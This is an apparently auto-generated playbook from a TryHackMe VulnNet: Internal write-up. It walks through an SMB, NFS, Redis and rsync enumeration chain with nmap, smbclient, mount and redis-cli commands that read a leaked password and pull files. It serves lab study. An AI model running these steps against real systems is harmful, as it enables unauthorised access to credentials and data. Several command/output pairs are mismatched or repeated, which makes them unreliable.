# VulnNet: Internal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9745DE6B43400C47`
> Repository: Aymwvn/CTF-Writeups
> Original path: network/thm_vulnnet_internal/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/network/thm_vulnnet_internal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** medium

## Description

No web app, no single exploit — this box is a pure enumeration chain. Every service leaks just enough to unlock the next one: SMB → NFS → a config file → Redis → a Base64 blob → rsync credentials → filesystem write access → SSH → an internal-only CI/CD server → command execution as root. The real skill being tested is the *mindset*, not any one tool: for every open port, ask what it is, what it reveals, and what it hands you next.

## Concept

No web app, no single exploit — this box is a pure enumeration chain. Every service leaks just enough to unlock the next one: SMB → NFS → a config file → Redis → a Base64 blob → rsync credentials → filesystem write access → SSH → an internal-only CI/CD server → command execution as root. The real skill being tested is the *mindset*, not any one tool: for every open port, ask what it is, what it reveals, and what it hands you next.

## Objective

No web app, no single exploit — this box is a pure enumeration chain. Every service leaks just enough to unlock the next one: SMB → NFS → a config file → Redis → a Base64 blob → rsync credentials → filesystem write access → SSH → an internal-only CI/CD server → command execution as root. The real skill being tested is the *mindset*, not any one tool: for every open port, ask what it is, what it reveals, and what it hands you next.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 10/10 snippets parsed; none executed.

## Indicators

- Network Services Enumeration SMB / NULL Session Enumeration NFS Mounting & Config Analysis Redis Enumeration Base64 Decoding Rsync Module Abuse SSH authorized_keys Foothold Interna

## Tools

nmap, strings, file, smbclient

## Phases

### recon: 1. Nmap Scan

Six open services worth investigating: SSH, rpcbind, SMB (x2 ports), rsync, and NFS. rpcbind + nfs together is the classic pairing to expect NFS enumeration next; rsync this exposed is unusual and worth remembering for later.

```bash
nmap -sV -O {target_ip}
```

**Expected:** 22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
111/tcp  open  rpcbind     2-4 (RPC #100000)
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
873/tcp  open  rsync       (protocol version 31)
2049/tcp open  nfs         3-4 (RPC #100003)
9090/tcp filtered zeus-admin

### enumeration: 2. SMB Enumeration

No credentials needed — a NULL session works here, and the shares disk is readable. Connecting directly: Not captured — the cat services.txt output was cut off in the screenshot before the flag/content rendered.

```bash
smbmap -H {target_ip}
```

**Expected:** [+] IP: {target_ip}:445   Name: {target_ip}   Status: NULL Session
    Disk      Permissions   Comment
    print$    NO ACCESS     Printer Drivers
    shares    READ ONLY     VulnNet Business Shares
    IPC$      NO ACCESS     IPC Service

### enumeration: 2. SMB Enumeration (command 2)

No credentials needed — a NULL session works here, and the shares disk is readable. Connecting directly: Not captured — the cat services.txt output was cut off in the screenshot before the flag/content rendered.

```bash
smbclient //{target_ip}/shares
```

**Expected:** [+] IP: {target_ip}:445   Name: {target_ip}   Status: NULL Session
    Disk      Permissions   Comment
    print$    NO ACCESS     Printer Drivers
    shares    READ ONLY     VulnNet Business Shares
    IPC$      NO ACCESS     IPC Service

### enumeration: 2. SMB Enumeration (command 3)

No credentials needed — a NULL session works here, and the shares disk is readable. Connecting directly: Not captured — the cat services.txt output was cut off in the screenshot before the flag/content rendered.

Documented artifact:
smb: \> cd temp
smb: \temp\> ls
  services.txt   N   38   Sat Feb  6 06:45:09 2021
smb: \temp\> get services.txt

**Expected:** [+] IP: {target_ip}:445   Name: {target_ip}   Status: NULL Session
    Disk      Permissions   Comment
    print$    NO ACCESS     Printer Drivers
    shares    READ ONLY     VulnNet Business Shares
    IPC$      NO ACCESS     IPC Service

### enumeration: 3. NFS Enumeration

The * means the export isn't restricted to a specific client — it doesn't automatically mean write access, just that mounting itself isn't gated by source IP. Mounting it: Config directories are always worth digging through — they routinely leak passwords, API keys, and connection strings. The redis folder is the obvious next stop given Redis wasn't even in the original port scan (meaning it's probably internal-only, and this config directory is the only way to learn about it at all).

```bash
showmount -e {target_ip}
```

**Expected:** hp  init  opt  profile.d  redis  vim  wildmidi

### enumeration: 3. NFS Enumeration (command 2)

The * means the export isn't restricted to a specific client — it doesn't automatically mean write access, just that mounting itself isn't gated by source IP. Mounting it: Config directories are always worth digging through — they routinely leak passwords, API keys, and connection strings. The redis folder is the obvious next stop given Redis wasn't even in the original port scan (meaning it's probably internal-only, and this config directory is the only way to learn about it at all).

```bash
Export list for {target_ip}:
/opt/conf *
```

**Expected:** hp  init  opt  profile.d  redis  vim  wildmidi

### enumeration: 3. NFS Enumeration (command 3)

The * means the export isn't restricted to a specific client — it doesn't automatically mean write access, just that mounting itself isn't gated by source IP. Mounting it: Config directories are always worth digging through — they routinely leak passwords, API keys, and connection strings. The redis folder is the obvious next stop given Redis wasn't even in the original port scan (meaning it's probably internal-only, and this config directory is the only way to learn about it at all).

```bash
sudo mkdir -p /mnt/conf
sudo mount -t nfs {target_ip}:/opt/conf /mnt/conf
cd /mnt/conf
ls -la
```

**Expected:** hp  init  opt  profile.d  redis  vim  wildmidi

### analysis: 4. Config File Leak — Redis Password

A real Redis password, sitting in plaintext in a config file exposed over an unauthenticated NFS mount.

```bash
cd redis
cat redis.conf | grep "pass"
```

**Expected:** requirepass "B65Hx562F..."

### enumeration: 5. Redis Enumeration

Not captured — the GET "internal flag" output was cut off before the value rendered in the screenshot. The more interesting key for progressing the chain is authlist — a Redis list (LRANGE authlist 0 -1) containing Base64-encoded strings that decode to rsync connection details and a password once run through base64 -d.

```bash
redis-cli -h {target_ip} -p 6379 -a "B65Hx562F..."
```

**Expected:** output was cut off before the value rendered in the screenshot.

### enumeration: 5. Redis Enumeration (command 2)

Not captured — the GET "internal flag" output was cut off before the value rendered in the screenshot. The more interesting key for progressing the chain is authlist — a Redis list (LRANGE authlist 0 -1) containing Base64-encoded strings that decode to rsync connection details and a password once run through base64 -d.

Documented artifact:
{target_ip}:6379> KEYS *
1) "internal flag"
2) "int"
3) "marketlist"
4) "tmp"
5) "authlist"
{target_ip}:6379> GET "internal flag"

**Expected:** output was cut off before the value rendered in the screenshot.

### analysis: 6. Rsync — Filesystem Access

With rsync credentials in hand, listing the exposed module confirms it maps to a real user's home directory: Pulling it down: Not captured — the cat user.txt output was cut off before the flag value rendered in the screenshot.

```bash
rsync -av rsync://rsync-connect@{target_ip}/files/sys-internal | grep "user.txt"
```

**Expected:** -rw-------          38 2021/02/06 06:54:25 sys-internal/user.txt

### analysis: 6. Rsync — Filesystem Access (command 2)

With rsync credentials in hand, listing the exposed module confirms it maps to a real user's home directory: Pulling it down: Not captured — the cat user.txt output was cut off before the flag value rendered in the screenshot.

```bash
rsync -av rsync://rsync-connect@{target_ip}/files/sys-internal/user.txt .
cat user.txt
```

**Expected:** -rw-------          38 2021/02/06 06:54:25 sys-internal/user.txt

## Lessons Learned

- This box is a masterclass in the fact that most real intrusions aren't a single dramatic exploit — they're a chain of small information leaks, each one unremarkable on its own: Five things worth internalizing for future boxes or real recon work: 1.
- A NULL SMB session is still worth checking every time.
- No credentials, no exploit — just an anonymous connection that happened to be left readable.
- Config files are some of the highest-value loot on any exported filesystem.
- redis.conf here directly contained a live password in plaintext.
- Anything that looks Base64-encoded is one base64 -d away from readable — always decode and check before moving on.

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `network/thm_vulnnet_internal/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/network/thm_vulnnet_internal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
